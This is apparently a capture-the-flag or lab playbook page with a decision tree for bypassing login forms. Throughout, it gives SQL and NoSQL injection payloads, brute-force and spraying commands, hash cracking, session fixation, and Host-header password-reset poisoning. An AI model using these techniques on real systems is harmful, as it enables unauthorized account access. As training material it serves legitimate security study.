# Path: get past the login

Use when: a login form or a 401 popup stands between you and the app. Once you are in (any user)
→ [auth-escalate](auth-escalate.md).
Always first: **creds already in hand?** (card, page text, comments, a leak) → try them. None → §1.

## 1. Browser popup (401 Basic)
`curl -si $T/` shows `401` + `WWW-Authenticate: Basic realm="…"`.
```bash
python scripts/auth/basic_auth_brute.py $T/ -C wordlists/passwords/default-creds-combo.txt
```
| You see | Go |
|---|---|
| 200 with one combo | done (auth1). Realm/product name → its vendor default ([default-creds](../03-auth/default-creds.md)) |
| nothing | product defaults for the realm (`tomcat-default-combos.txt`…), then [recon-leak](recon-leak.md) for creds, then §6 brute with a known user |

## 2. Form: 30-second defaults
`admin:admin`, `admin:password`, `admin:admin123`, `<product>:<product>`, `guest:guest`, `test:test`.
| You see | Go |
|---|---|
| in | [auth-escalate](auth-escalate.md) |
| "account locked" after N | stop guessing → §3, §5, [recon-leak](recon-leak.md) |
| still out | §3 |

## 3. Is the login SQL? (cheap and decisive)
Username `zzz'` / password `x`, then `zzz''` / `x`.
| You see | Go |
|---|---|
| `'` → 500 / SQL error / different message, `''` → normal "invalid" | SQLi → `admin'-- -` → in? done (sqli1). Not in → [sqli §2 login](sqli.md#2-its-a-login-form) |
| "Bad password." (not "Unknown user.") for `zzz' OR '1'='1` | SQLi, password checked in code → forge a row: [auth-bypass](../06-sqli/auth-bypass.md) (mt3) |
| same as any wrong login | not SQL (or blind) → §4 (come back with `sqli_probe.py --data` later) |
| JSON login on Node/Mongo | try `{"username":"admin","password":{"$ne":"x"}}` → [nosqli](../05-injection/nosqli.md) |

## 4. Who exists? (user enumeration, CWE-204)
Same wrong password, two usernames: `zzzzzz` and `admin` (and names from the site: team page, emails, authors).
| You see | Go |
|---|---|
| different text ("Unknown user" vs "Bad password") / status / length / **time** | enumerate: `python scripts/auth/user_enum.py $T/login --user-field u --pass-field p -U users.txt --invalid-text 'Unknown'` → §5 with the valid users (auth10) |
| identical answers | try the **register** ("taken") and **forgot password** ("no such user") forms; still identical → §5 with `admin` |

Names → usernames: `python scripts/auth/username_gen.py "Priya Natarajan"` ([user-enumeration](../03-auth/user-enumeration.md)).

## 5. Valid user, no password
| Situation | Do |
|---|---|
| a "default onboarding password" mentioned anywhere (`Welcome1`, `<Company>2024`, `changeme`) | **spray** it over all valid users: `login_brute.py -U valid.txt -p 'Welcome1'` (auth10) |
| no lockout after 20 wrong tries | brute: `python scripts/auth/login_brute.py $T/login -u <user> -P wordlists/passwords/top-1000.txt --fail-text 'Invalid'` (auth13) |
| top-1000 fails | context words: `python scripts/auth/mutate.py <company> <product> 2024 > ctx.txt` → brute again |
| CSRF token in the form | `--csrf-field csrf_token` |
| lockout / captcha | not this way → §8 reset, [recon-leak](recon-leak.md) for creds |

Notes: [brute-force](../03-auth/brute-force.md), [tools/hydra](../tools/hydra.md)

## 6. A hash instead of a password (from a leak / dump)
| Looks like | Do |
|---|---|
| ends with `=`, letters+digits | base64 → decode, it's the password (auth12) |
| 32 / 40 / 64 hex | MD5 / SHA1 / SHA256 → `hashcat -m 0/100/1400 h.txt wordlists/passwords/10k-most-common.txt` |
| `$2b$`, `$argon2` | slow → small list only, or find another way |
Notes: [credential-storage](../03-auth/credential-storage.md), [hashcat-john](../tools/hashcat-john.md)

## 7. A bot logs in for you
"Our verifier / registrar / admin checks the link you send" + a session cookie exists **before** login.
| Check | You see | Go |
|---|---|---|
| cookie before login vs after login | **same** value | session fixation: give the bot a link/sid you know → reuse it (auth5) |
| a sibling subdomain sets a cookie with `Domain=.parent` | you can plant the sid | cookie-scope fixation (auth6) |
```bash
python scripts/auth/session_fixation.py $T --bot /helpdesk/verify-link --data "link=$T/" --check /dashboard
```
Note: [session-fixation](../03-auth/session-fixation.md). Bot that renders your HTML → [xss](xss.md).

## 8. Forgot password / reset
Request a reset for **your** account first and look at the token.
| You see | Go |
|---|---|
| token / link printed in the response or a page | request one for the victim, read it |
| token looks like a hash | `python scripts/auth/token_recipe.py <token> --user you --no-time` → same recipe for `admin` (auth11) |
| token = time-based | [predictable-tokens](../03-auth/predictable-tokens.md) |
| reset link built from `Host:` | send the reset with `-H 'Host: you'` (bot clicks → you get the token) |
| security question | guessable from public info / brute |
Note: [password-reset](../03-auth/password-reset.md)

## 9. Can you register?
Register a normal account → in → [auth-escalate](auth-escalate.md) (and try adding `role=admin` /
`isAdmin=true` to the register request: [mass-assignment](../04-access-control/mass-assignment.md)).

Nothing worked → the login is not the way in: look for a page **not** behind the login
([recon-leak](recon-leak.md)) or a session id that leaks ([auth-escalate §2](auth-escalate.md#2-session-ids-that-leak)).
